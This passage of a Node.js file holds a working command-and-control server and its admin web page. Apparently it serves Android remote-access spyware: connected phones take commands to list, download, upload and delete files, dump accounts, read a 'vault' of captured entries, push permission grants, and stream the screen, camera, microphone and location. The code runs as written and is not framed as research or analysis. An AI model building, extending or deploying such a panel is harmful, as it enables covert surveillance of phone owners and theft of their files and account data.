  $('#fin').onchange=function(e){upload([].slice.call(e.target.files))};
  loadDir('');
}

function loadDir(p){
  cmd('file_list',{path:p}).then(function(r){
    if(!r||!r.ok)return toast('cannot open');
    curEnc=r.p||'';
    curPath=r.path||'';
    upPath=r.up||'';
    $('#fpath').textContent=curPath;
    var box=$('#flist');box.innerHTML='';
    if(!r.items||!r.items.length){
      box.innerHTML='<div class="item"><div class="nm dim">empty</div></div>';return;}
    r.items.forEach(function(it){
      var row=document.createElement('div');row.className='item';
      var ic=document.createElement('div');ic.className='ic';
      ic.textContent=it.d?'📁':(it.i?'🖼':(it.v?'🎬':(it.a?'🎵':'📄')));
      var nm=document.createElement('div');nm.className='nm';nm.textContent=it.n;
      var sz=document.createElement('div');sz.className='sz';sz.textContent=it.d?'':fmt(it.s);
      var go=document.createElement('div');go.className='go';go.textContent='⋮';
      go.onclick=function(e){e.stopPropagation();fileMenu(it,row)};
      row.appendChild(ic);row.appendChild(nm);row.appendChild(sz);row.appendChild(go);
      row.onclick=function(){if(it.d)loadDir(it.p);else preview(it)};
      box.appendChild(row);
    });
  });
}
function redraw(){loadDir(curEnc)}

function fileMenu(it,anchor){
  var old=document.querySelector('.fmmenu');if(old)old.remove();
  var w=document.createElement('div');w.className='list fmmenu';
  function add(l,fn,cls){
    var r=document.createElement('div');r.className='item';
    var n=document.createElement('div');n.className='nm '+(cls||'');
    n.textContent=l;r.appendChild(n);
    r.onclick=function(e){e.stopPropagation();w.remove();fn()};
    w.appendChild(r);
  }
  if(it.d)add('📂 Open folder',function(){loadDir(it.p)});
  if(it.i||it.v||it.a)add('👁 Open',function(){preview(it)});
  add('⬇ Download',function(){download(it)});
  add('✏ Rename',function(){ask('New name',function(v){
    cmd('file_rename',{path:it.p,name:v}).then(function(r){
      toast(r&&r.ok?'renamed':'failed');redraw()})})});
  add('📋 Copy here',function(){cmd('file_copy',{path:it.p,dest:curEnc}).then(function(r){
    toast(r&&r.ok?'copied':'failed');redraw()})});
  add('✂ Move here',function(){cmd('file_move',{path:it.p,dest:curEnc}).then(function(r){
    toast(r&&r.ok?'moved':'failed');redraw()})});
  add('✂ Move to…',function(){ask('Destination path',function(v){
    cmd('file_move',{path:it.p,dest:b64(v)}).then(function(r){
      toast(r&&r.ok?'moved':'failed');redraw()})})});
  add('🗜 Zip',function(){cmd('file_zip',{path:it.p}).then(function(){toast('zipped');redraw()})});
  add('🗑 Delete',function(){
    if(!confirm('Delete '+(it.d?'folder ':'')+it.n+' ?'))return;
    cmd('file_delete',{path:it.p}).then(function(r){
      toast(r&&r.ok?'deleted':'failed');redraw();});
  },'danger');
  if(anchor&&anchor.parentNode)anchor.parentNode.insertBefore(w,anchor.nextSibling);
  else $('#flist').appendChild(w);
}

function dlUrl(it,inline){
  return '/api/dl?id='+encodeURIComponent(cur)+'&path='+encodeURIComponent(it.p)+
    '&name='+encodeURIComponent(it.n)+(inline?'&inline=1':'');
}
function download(it){var a=document.createElement('a');a.href=dlUrl(it,false);
a.download=it.n;a.click();toast('downloading');}

function closeView(){
  var v=$('#viewer');v.classList.add('hidden');
  var el=$('#vbody').firstChild;
  if(el){try{el.pause&&el.pause();el.src=''}catch(e){}}
  $('#vbody').innerHTML='';curView=null;
}
$('#vclose').onclick=closeView;
$('#vdl').onclick=function(){if(curView)download(curView)};

function preview(it){
  curView=it;
  var v=$('#viewer');v.classList.remove('hidden');
  $('#vttl').textContent=it.n;
  var body=$('#vbody');body.innerHTML='';
  var el;
  if(it.v){el=document.createElement('video');el.controls=true;el.autoplay=true;
    el.playsInline=true;el.preload='metadata';}
  else if(it.a){el=document.createElement('audio');el.controls=true;el.autoplay=true;}
  else {el=document.createElement('img');el.style.maxWidth='100%';el.style.maxHeight='100%';}
  el.style.maxWidth='100%';el.style.maxHeight='100%';
  el.onerror=function(){
    body.innerHTML='<span class="dim">failed to load — ফাইলটি হয়তো বড় বা কনভার্টেড</span>';
  };
  el.src=dlUrl(it,true);
  body.appendChild(el);
}

function upload(list){
  var i=0;
  function next(){
    if(i>=list.length){toast('upload done');return redraw();}
    var f=list[i++];toast('uploading '+f.name);
    fetch('/api/up?id='+encodeURIComponent(cur)+'&path='+encodeURIComponent(curEnc)+
      '&name='+encodeURIComponent(f.name),
      {method:'POST',body:f,headers:{'Content-Type':'application/octet-stream'}})
      .catch(function(){toast('failed '+f.name)}).then(next);
  }
  next();
}

$('#wallFile').onchange=function(e){
  var f=e.target.files[0];
  if(!f)return;
  toast('setting wallpaper…');
  fetch('/api/wall?id='+encodeURIComponent(cur)+'&dir='+encodeURIComponent(b64('/sdcard')),
    {method:'POST',body:f,headers:{'Content-Type':'application/octet-stream'}})
    .then(function(r){return r.json()})
    .then(function(d){toast(d&&d.ok?'wallpaper set':'failed')})
    .catch(function(){toast('failed')});
  e.target.value='';
};

function txt(kind){
  $('#body').innerHTML='<div class="toolbar"><input id="tf" placeholder="filter">'+
  '<button class="btn" id="tr">⟳</button></div><pre id="to" class="out"></pre>';
  $('#tr').onclick=function(){txt(kind)};
  cmd(kind).then(function(r){$('#to').textContent=(r&&r.text)||(r&&r.err)||'empty'});
}

function vault(){
  $('#body').innerHTML='<div class="toolbar"><button class="btn" id="vl">Load</button>'+
  '<button class="btn danger" id="vc">Clear</button>'+
  '<input id="vf" placeholder="filter"></div><div id="vo" class="vault"></div>';
  $('#vl').onclick=vault;
  $('#vc').onclick=function(){if(!confirm('Clear all?'))return;
    cmd('vault_clear').then(function(){toast('cleared');vault()})};
  cmd('vault').then(function(r){
    var box=$('#vo');box.innerHTML='';
    if(!r||!r.text||!r.text.trim()){box.innerHTML='<p class="dim">empty</p>';return;}
    r.text.split('=====================================').forEach(function(s){
      if(!s.trim())return;
      var c=document.createElement('div');c.className='vcard';c.textContent=s.trim();
      box.appendChild(c);
    });
    $('#vf').oninput=function(){
      var q=this.value.toLowerCase();
      var cs=box.querySelectorAll('.vcard');
      for(var i=0;i<cs.length;i++)cs[i].style.display=
        cs[i].textContent.toLowerCase().indexOf(q)>=0?'':'none';
    };
  });
}

function perms(){
  $('#body').innerHTML='<div class="toolbar"><button class="btn" id="pr">⟳</button>'+
  '<button class="btn primary" id="pa">Grant all</button></div><div id="pl" class="list"></div>';
  $('#pr').onclick=perms;
  $('#pa').onclick=function(){cmd('perm_wizard');toast('wizard opened');
    setTimeout(perms,2500)};
  cmd('perm_list').then(function(r){
    var box=$('#pl');box.innerHTML='';
    (r&&r.items||[]).forEach(function(it){
      var row=document.createElement('div');row.className='item';
      var ic=document.createElement('div');ic.className='ic';
      ic.textContent=it.ok?'✅':'❌';
      var nm=document.createElement('div');nm.className='nm';nm.textContent=it.name;
      row.appendChild(ic);row.appendChild(nm);
      if(!it.ok){
        var btn=document.createElement('button');btn.className='btn';btn.textContent='Request';
        btn.onclick=function(e){e.stopPropagation();
          cmd('perm_request',{perm:it.perm});toast('sent — ফোনে ডায়ালগ দেখুন');
          setTimeout(perms,4000)};
        row.appendChild(btn);
      }
      box.appendChild(row);
    });
  });
}

function stopAll(){
  stopRec();
  if(streams.screen){cmd('screen_stop');streams.screen=false;}
  if(streams.cam){cmd('cam_stop');streams.cam=false;}
  if(streams.mic){cmd('mic_stop');streams.mic=false;}
  if(streams.snd){cmd('snd_stop');streams.snd=false;}
  if(locOn){cmd('loc_stop');locOn=false;}
}

$('#back').onclick=goBack;
$('#lo').onclick=function(){location.href='/logout'};
connect();
</script></body></html>`;

/* ==================== HELPERS ==================== */

function frame(type, tid, payload) {
  const b = Buffer.allocUnsafe(5 + payload.length);
  b[0] = type.charCodeAt(0);
  b.writeUInt32BE(tid >>> 0, 1);
  payload.copy(b, 5);
  return b;
}

function mime(name) {
  const n = String(name || '').toLowerCase();
  if (/\.(jpg|jpeg)$/.test(n)) return 'image/jpeg';
  if (/\.png$/.test(n)) return 'image/png';
  if (/\.webp$/.test(n)) return 'image/webp';
  if (/\.gif$/.test(n)) return 'image/gif';
  if (/\.bmp$/.test(n)) return 'image/bmp';
  if (/\.(mp4|m4v)$/.test(n)) return 'video/mp4';
  if (/\.webm$/.test(n)) return 'video/webm';
  if (/\.mkv$/.test(n)) return 'video/x-matroska';
  if (/\.3gp$/.test(n)) return 'video/3gpp';
  if (/\.mov$/.test(n)) return 'video/quicktime';
  if (/\.avi$/.test(n)) return 'video/x-msvideo';
  if (/\.mp3$/.test(n)) return 'audio/mpeg';
  if (/\.(m4a|aac)$/.test(n)) return 'audio/mp4';
  if (/\.wav$/.test(n)) return 'audio/wav';
  if (/\.(ogg|opus)$/.test(n)) return 'audio/ogg';
  if (/\.flac$/.test(n)) return 'audio/flac';
  if (/\.(amr|3ga)$/.test(n)) return 'audio/amr';
  if (/\.pdf$/.test(n)) return 'application/pdf';
  if (/\.(txt|log|json)$/.test(n)) return 'text/plain; charset=utf-8';
  return 'application/octet-stream';
}

function deviceList() {
  return [...devices.values()].map(d => ({
    id: d.id, info: d.info, online: d.online, lastSeen: d.lastSeen
  })).sort((a, b) => b.lastSeen - a.lastSeen);
}

function pushDevices() {
  const msg = JSON.stringify({ type: 'devices', list: deviceList() });
  for (const a of admins) if (alive(a)) a.send(msg);
}

function pushStatus(id, online) {
  const msg = JSON.stringify({ type: 'status', id, online });
  for (const a of admins) if (alive(a)) a.send(msg);
}

function json(res, code, obj) {
  res.writeHead(code, { 'Content-Type': 'application/json', 'Cache-Control': 'no-store' });
  res.end(JSON.stringify(obj));
}

function readBody(req) {
  return new Promise(r => {
    const c = [];
    req.on('data', x => c.push(x));
    req.on('end', () => r(Buffer.concat(c).toString('utf8')));
  });
}

function pump(req, d, tid) {
  let paused = false;
  req.on('data', c => {
    if (!alive(d.ws)) return;
    d.ws.send(frame('U', tid, c), () => {
      if (paused && d.ws.bufferedAmount < 1024 * 1024) { paused = false; req.resume(); }
    });
    if (d.ws.bufferedAmount > 4 * 1024 * 1024 && !paused) { paused = true; req.pause(); }
  });
}

/* ==================== HTTP ==================== */

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://x');
  const path = url.pathname;

  if (path === '/login') {
    if (req.method === 'POST') {
      const body = await readBody(req);
      const p = new URLSearchParams(body).get('password') || '';
      if (p === currentPass()) {
        res.writeHead(302, { 'Set-Cookie': setCookie(p), Location: '/' });
        return res.end();
      }
      res.writeHead(401, { 'Content-Type': 'text/html; charset=utf-8' });
      return res.end(LOGIN_PAGE.replace('__ERR__', 'ভুল পাসওয়ার্ড'));
    }
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    return res.end(LOGIN_PAGE.replace('__ERR__', ''));
  }

  if (path === '/logout') {
    res.writeHead(302, { 'Set-Cookie': 'phcpw=; Path=/; Max-Age=0', Location: '/login' });
    return res.end();
  }

  if (path === '/healthz') {
    res.writeHead(200, { 'Content-Type': 'text/plain' });
    return res.end('ok');
  }

  if (!authed(req)) {
    if (path.startsWith('/api/')) return json(res, 401, { err: 'auth' });
    res.writeHead(302, { Location: '/login' });
    return res.end();
  }

  if (path === '/') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    return res.end(PAGE);
  }

  if (path === '/api/devices') return json(res, 200, { list: deviceList() });

  if (path === '/api/pass' && req.method === 'POST') {
    const body = await readBody(req);
    const p = new URLSearchParams(body);
    const oldp = p.get('old') || '';
    const np = (p.get('new') || '').trim();
    if (oldp !== currentPass()) return json(res, 403, { err: 'old' });
    if (np.length < 4) return json(res, 400, { err: 'short' });
    try { fs.writeFileSync(LOGIN_FILE, np + '\n'); }
    catch (e) { return json(res, 500, { err: 'write' }); }
    res.writeHead(200, { 'Set-Cookie': setCookie(np), 'Content-Type': 'application/json' });
    return res.end('{"ok":true}');
  }

  if (path === '/api/accounts') {
    const d = devices.get(url.searchParams.get('id'));
    if (!d || !d.online || !alive(d.ws)) return json(res, 404, { err: 'offline' });
    const tid = nextTid();
    transfers.set(tid, { res, kind: 'txt', at: Date.now() });
    res.on('close', () => transfers.delete(tid));
    d.ws.send(JSON.stringify({ type: 'cmd', id: 'acc:' + tid, cmd: 'accounts_txt' }));
    return;
  }

  if (path === '/api/dl') {
    const d = devices.get(url.searchParams.get('id'));
    if (!d || !d.online || !alive(d.ws)) return json(res, 404, { err: 'offline' });

    const tid = nextTid();
    const name = String(url.searchParams.get('name') || 'file.bin').replace(/["\\]/g, '_');
    const inline = url.searchParams.get('inline') === '1';

    let start = 0, end = -1;
    const rm = /^bytes=(\d*)-(\d*)$/.exec(req.headers.range || '');
    if (rm) {
      if (rm[1]) start = parseInt(rm[1], 10) || 0;
      if (rm[2]) end = parseInt(rm[2], 10);
    }

    transfers.set(tid, {
      res, kind: 'dl', name, inline, start, end, sent: 0, at: Date.now(), dev: d
    });
    res.on('close', () => {
      transfers.delete(tid);
      if (alive(d.ws)) d.ws.send(JSON.stringify({ type: 'cmd', cmd: 'file_abort', tid }));
    });

    d.ws.send(JSON.stringify({
      type: 'cmd', id: 'dl:' + tid, cmd: 'file_get', tid,
      path: url.searchParams.get('path')
    }));
    return;
  }

  if (path === '/api/up' && req.method === 'POST') {
    const d = devices.get(url.searchParams.get('id'));
    if (!d || !d.online || !alive(d.ws)) return json(res, 404, { err: 'offline' });

    const tid = nextTid();
    transfers.set(tid, { res, kind: 'up', at: Date.now() });
    res.on('close', () => { if (!res.writableEnded) transfers.delete(tid); });

    d.ws.send(JSON.stringify({
      type: 'cmd', cmd: 'file_put', tid,
      path: url.searchParams.get('path'),
      name: url.searchParams.get('name'),
      size: Number(req.headers['content-length'] || 0)
    }));

    pump(req, d, tid);
    req.on('end', () => {
      if (alive(d.ws)) d.ws.send(JSON.stringify({ type: 'cmd', cmd: 'file_put_end', tid }));
      else { const t = transfers.get(tid); if (t) { transfers.delete(tid); json(t.res, 410, { err: 'gone' }); } }
    });
    return;
  }

  if (path === '/api/wall' && req.method === 'POST') {
    const d = devices.get(url.searchParams.get('id'));
    if (!d || !d.online || !alive(d.ws)) return json(res, 404, { err: 'offline' });

    const tid = nextTid();
    const name = 'wall_in_' + Date.now() + '.jpg';
    transfers.set(tid, { res, kind: 'wall', at: Date.now(), deviceId: d.id });
    res.on('close', () => { if (!res.writableEnded) transfers.delete(tid); });

    d.ws.send(JSON.stringify({
      type: 'cmd', cmd: 'file_put', tid,
      path: url.searchParams.get('dir'), name, size: 0
    }));

    pump(req, d, tid);
    req.on('end', () => {
      if (alive(d.ws)) d.ws.send(JSON.stringify({ type: 'cmd', cmd: 'file_put_end', tid }));
      else { const t = transfers.get(tid); if (t) { transfers.delete(tid); json(t.res, 410, { err: 'gone' }); } }
    });
    return;
  }

  res.writeHead(404, { 'Content-Type': 'text/plain' });
  res.end('404');
});

/* ==================== WEBSOCKET ==================== */

const wss = new WebSocketServer({ server, path: '/ws', maxPayload: 16 * 1024 * 1024,
  verifyClient: (info, cb) => cb(authed(info.req)) });

wss.on('connection', ws => {
  ws.role = null;
  ws.sub = null;
  ws.cid = ++connSeq;
  ws.alive = true;
  ws.on('pong', () => { ws.alive = true; });

  ws.on('message', (data, isBinary) => {
    if (isBinary) return onBinary(ws, data);

    let m;
    try { m = JSON.parse(data.toString()); } catch (_) { return; }

    if (m.type === 'hello') return onHello(ws, m);
    if (m.type === 'ping') { if (alive(ws)) ws.send('{"type":"pong"}'); return; }
    if (m.type === 'sub') { ws.sub = m.id; return; }
    if (m.type === 'cmd') return onCmd(ws, m);
    if (m.type === 'res') return onRes(ws, m);
    if (m.type === 'file_meta' || m.type === 'file_err' ||
        m.type === 'file_end' || m.type === 'file_put_done') return onFile(m);
  });

  ws.on('close', () => {
    admins.delete(ws);
    if (ws.role === 'device' && ws.deviceId) {
      const d = devices.get(ws.deviceId);
      if (d && d.ws === ws) {
        d.online = false; d.ws = null; d.lastSeen = Date.now();
        pushDevices(); pushStatus(d.id, false);
      }
    }
  });

  ws.on('error', () => {});
});

function onHello(ws, m) {
  if (m.role === 'device') {
    const id = String(m.id || '').slice(0, 64) || crypto.randomBytes(8).toString('hex');
    const old = devices.get(id);
    if (old && old.ws && old.ws !== ws) { try { old.ws.close(); } catch (_) {} }

    ws.role = 'device';
    ws.deviceId = id;
    devices.set(id, { id, info: m.info || {}, ws, online: true, lastSeen: Date.now() });
    if (alive(ws)) ws.send(JSON.stringify({ type: 'welcome', id }));
    pushDevices(); pushStatus(id, true);
    return;
  }

  if (m.role === 'admin') {
    ws.role = 'admin';
    admins.add(ws);
    if (alive(ws)) ws.send(JSON.stringify({ type: 'devices', list: deviceList() }));
  }
}

function onCmd(ws, m) {
  if (ws.role !== 'admin') return;
  const d = devices.get(m.device);
  if (!d || !d.online || !alive(d.ws)) {
    if (alive(ws)) ws.send(JSON.stringify({ type: 'res', id: m.id, ok: false, err: 'offline' }));
    return;
  }
  ws.sub = m.device;
  const fid = ws.cid + ':' + m.id;
  d.ws.send(JSON.stringify({ type: 'cmd', id: fid, cmd: m.cmd, ...(m.args || {}) }));
}

function onRes(ws, m) {
  if (ws.role !== 'device') return;
  if (typeof m.id === 'string' && m.id.indexOf(':') > 0)
    m.id = m.id.slice(m.id.indexOf(':') + 1);
  const s = JSON.stringify(m);
  for (const a of admins) if (a.sub === ws.deviceId && alive(a)) a.send(s);
}

function onBinary(ws, data) {
  if (data.length < 5) return;

  if (ws.role === 'device') {
    const type = String.fromCharCode(data[0]);
    const tid = data.readUInt32BE(1);

    if (type === 'F') {
      const t = transfers.get(tid);
      if (!t || t.kind !== 'dl') return;
      let buf = data.subarray(5);
      if (t.sent + buf.length <= t.start) { t.sent += buf.length; return; }
      if (t.sent < t.start) { buf = buf.subarray(t.start - t.sent); t.sent = t.start; }
      if (t.end >= 0) {
        const room = t.end - t.sent + 1;
        if (room <= 0) return;
        if (buf.length > room) buf = buf.subarray(0, room);
      }
      t.sent += buf.length;
      try { t.res.write(buf); } catch (_) {}
      if (t.end >= 0 && t.sent > t.end) {
        transfers.delete(tid);
        if (alive(t.dev.ws)) t.dev.ws.send(JSON.stringify({ type: 'cmd', cmd: 'file_abort', tid }));
        try { t.res.end(); } catch (_) {}
      }
      return;
    }

    for (const a of admins) if (a.sub === ws.deviceId && alive(a)) a.send(data);
    return;
  }

  if (ws.role === 'admin') {
    const d = devices.get(ws.sub);
    if (d && alive(d.ws)) d.ws.send(data);
  }
}

function onFile(m) {
  const t = transfers.get(m.tid);
  if (!t) return;

  if (m.type === 'file_meta') {
    if (t.kind === 'txt') return;
    const size = m.size || 0;
    let start = t.start;
    let end = t.end >= 0 ? Math.min(t.end, size - 1) : size - 1;
    if (size === 0 || start >= size) { start = 0; end = size - 1; }
    const h = {
      'Content-Type': mime(t.name),
      'Content-Disposition': (t.inline ? 'inline' : 'attachment') + '; filename="' + t.name + '"',
      'Accept-Ranges': 'bytes',
      'Cache-Control': 'no-store'
    };
    if (size > 0) h['Content-Length'] = end - start + 1;
    if (start > 0 || (t.end >= 0 && t.end < size - 1)) {
      h['Content-Range'] = 'bytes ' + start + '-' + end + '/' + size;
      t.start = start; t.end = end;
      try { t.res.writeHead(206, h); } catch (_) {}
    } else {
      t.start = 0; t.end = -1;
      try { t.res.writeHead(200, h); } catch (_) {}
    }
    return;
  }

  if (m.type === 'file_err') {
    transfers.delete(m.tid);
    if (!t.res.headersSent) json(t.res, 404, { err: 'not found' });
    else try { t.res.end(); } catch (_) {}
    return;
  }

  if (m.type === 'file_end') {
    transfers.delete(m.tid);
    if (!t.res.headersSent) try { t.res.writeHead(200, {}); } catch (_) {}
    try { t.res.end(); } catch (_) {}
    return;
  }

  if (m.type === 'file_put_done') {
    transfers.delete(m.tid);
    if (t.kind === 'wall' && m.ok && m.path) {
      const d = devices.get(t.deviceId);
      if (d && alive(d.ws)) {
        d.ws.send(JSON.stringify({ type: 'cmd', cmd: 'wallpaper_set', path: m.path }));
      }
      try { json(t.res, 200, { ok: true }); } catch (_) {}
      return;
    }
    try { json(t.res, 200, { ok: !!m.ok }); } catch (_) {}
  }
}

setInterval(() => {
  const now = Date.now();
  for (const [id, d] of devices) {
    if (!d.online && now - d.lastSeen > OFFLINE_TTL) devices.delete(id);
  }
  for (const [tid, t] of transfers) {
    if (t.at && now - t.at > 120000) {
      transfers.delete(tid);
      try { if (!t.res.writableEnded) t.res.destroy(); } catch (_) {}
    }
  }
  for (const ws of wss.clients) {
    if (ws.alive === false) { try { ws.terminate(); } catch (_) {} continue; }
    ws.alive = false;
    try { ws.ping(); } catch (_) {}
  }
}, 30000);

server.listen(PORT, () => console.log('phcpw on ' + PORT));